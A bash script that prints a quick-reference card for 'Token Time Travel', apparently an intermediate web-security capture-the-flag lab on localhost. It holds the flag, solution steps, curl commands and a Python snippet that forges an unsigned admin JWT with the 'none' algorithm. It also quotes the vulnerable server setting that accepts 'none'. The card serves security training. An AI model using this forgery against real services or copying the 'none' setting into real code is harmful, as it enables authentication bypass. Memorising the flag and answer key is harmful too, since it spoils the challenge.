#!/bin/bash

# Quick Reference Card for Token Time Travel Challenge
# Print this for quick access during testing/demos

cat << 'EOF'
╔══════════════════════════════════════════════════════════════════╗
║              TOKEN TIME TRAVEL - QUICK REFERENCE                 ║
╚══════════════════════════════════════════════════════════════════╝

📋 CHALLENGE INFO
  Name: Token Time Travel
  Port: 8088
  Difficulty: Intermediate
  Category: Web Security / JWT / Cryptography
  Flag: 42BCN{jwt_t1m3_tr4v3l_m4st3r_2024}

🚀 QUICK START
  ./run.sh                    # Start the challenge
  ./test.sh                   # Test it's working
  ./solve.py                  # See reference solution
  
  URL: http://localhost:8088

📁 FILES
  app.py                      # Vulnerable Flask server
  templates/index.html        # Frontend interface
  challenge_spec.md           # Technical documentation (15KB)
  hints.md                    # 6-level hint system
  writeup.md                  # Complete solution
  SUMMARY.md                  # Overview and analysis
  COMPARISON.md               # vs. other challenges

🎯 SOLUTION STEPS
  1. Login → Get user token
  2. Decode token → Inspect claims
  3. Change alg to "none" in header
  4. Change role & username to "admin" in payload
  5. Re-encode without signature (keep trailing dot)
  6. Submit to /api/admin → Get flag

🔧 USEFUL COMMANDS
  # Get token
  curl -X POST http://localhost:8088/api/login \
    -H "Content-Type: application/json" \
    -d '{"username":"hacker"}'

  # Verify token
  curl -X POST http://localhost:8088/api/verify \
    -H "Content-Type: application/json" \
    -d '{"token":"YOUR_TOKEN"}'

  # Get flag (with forged token)
  curl -X GET http://localhost:8088/api/admin \
    -H "Authorization: Bearer YOUR_FORGED_TOKEN"

  # Get hint
  curl http://localhost:8088/api/hint?level=1

🐍 PYTHON SOLUTION
  import base64, json

  # Header with "none" algorithm
  header = {"alg": "none", "typ": "JWT"}
  payload = {
    "username": "admin",
    "role": "admin",
    "iat": 1698011000,
    "exp": 9999999999,
    "nbf": 1698011000
  }

  # Encode
  h = base64.urlsafe_b64encode(
    json.dumps(header, separators=(',',':')).encode()
  ).rstrip(b'=').decode()
  
  p = base64.urlsafe_b64encode(
    json.dumps(payload, separators=(',',':')).encode()
  ).rstrip(b'=').decode()

  # Create token (note trailing dot!)
  token = f"{h}.{p}."

🔍 DEBUGGING TIPS
  ✓ Use jwt.io to decode tokens
  ✓ Remember: base64URL not standard base64
  ✓ Don't forget trailing dot after payload
  ✓ Both username AND role must be "admin"
  ✓ Check JSON has no extra spaces

📚 LEARNING POINTS
  • JWT structure: header.payload.signature
  • "none" algorithm bypasses verification
  • Base64URL encoding specifics
  • Why signature verification matters
  • Real CVE: CVE-2015-9235

🛠️ DOCKER COMMANDS
  docker-compose up --build   # Start
  docker-compose logs -f      # View logs
  docker-compose down         # Stop
  docker-compose ps           # Status

🧪 TESTING
  ./test.sh                   # Run all tests
  
  Expected results:
  ✓ Service availability
  ✓ Login endpoint
  ✓ Token verification
  ✓ Admin denied for user token
  ✓ Token forging
  ✓ Admin access with forged token
  ✓ Hint system
  ✓ Public key endpoint

🎓 HINT LEVELS
  Level 1: JWT structure basics
  Level 2: What claims to change
  Level 3: Algorithm weaknesses
  Level 4: The "none" algorithm
  Level 5: Step-by-step modification
  Level 6: Complete solution with code

🔐 VULNERABILITY
  CWE-347: Improper Verification of Cryptographic Signature
  
  The server accepts "none" as a valid algorithm:
  algorithms=["HS256", "HS512", "none"]  # ← VULNERABLE!

💡 PRO TIPS
  • Don't brute force the secret - use "none" algorithm
  • The /api/pubkey endpoint is a red herring
  • Use Python for cleaner token manipulation
  • Test on /api/verify before trying admin
  • Copy tokens carefully (no line breaks)

📊 EXPECTED SOLVE TIME
  Beginners: 30-60 min (with hints)
  Intermediate: 15-30 min
  Advanced: 10-15 min

✅ SUCCESS CRITERIA
  Players should understand:
  ✓ JWT token structure
  ✓ Base64URL encoding
  ✓ "none" algorithm vulnerability  
  ✓ Why signature verification is critical
  ✓ How to properly implement JWT

╔══════════════════════════════════════════════════════════════════╗
║  For full documentation, see challenge_spec.md and writeup.md    ║
╚══════════════════════════════════════════════════════════════════╝
EOF
